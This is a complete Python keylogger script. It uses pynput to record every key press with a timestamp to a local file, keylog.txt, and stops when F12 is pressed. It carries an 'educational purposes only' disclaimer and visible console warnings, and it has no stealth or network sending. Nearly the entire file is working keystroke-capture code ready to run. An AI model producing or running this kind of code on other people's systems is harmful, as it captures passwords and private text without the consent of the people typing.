import logging
from pynput import keyboard
import time
import sys

# --- DISCLAIMER ---
# This tool is for EDUCATIONAL PURPOSES ONLY.
# Unauthorized use of keyloggers is illegal and unethical.
# Only use this on systems you own or have explicit permission to test.
# ------------------

print("="*60)
print("WARNING: This keylogger is for educational purposes only.")
print("Usage on unauthorized systems is strictly prohibited.")
print("Press F12 to STOP logging.")
print("="*60)

# Configure logging
logging.basicConfig(filename=("keylog.txt"), level=logging.DEBUG, format='%(asctime)s: %(message)s')

def on_press(key):
    try:
        logging.info(str(key))
        # print(f"Key pressed: {key}") # Optional: print to console
    except Exception as e:
        print(f"Error: {e}")

def on_release(key):
    if key == keyboard.Key.f12:
        print("\n[+] F12 pressed. Stopping keylogger...")
        return False # Stop listener

def main():
    print("[*] Keylogger started. Listening for keystrokes...")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
    print("[*] Keylogger stopped. Check 'keylog.txt' for logs.")

if __name__ == "__main__":
    main()
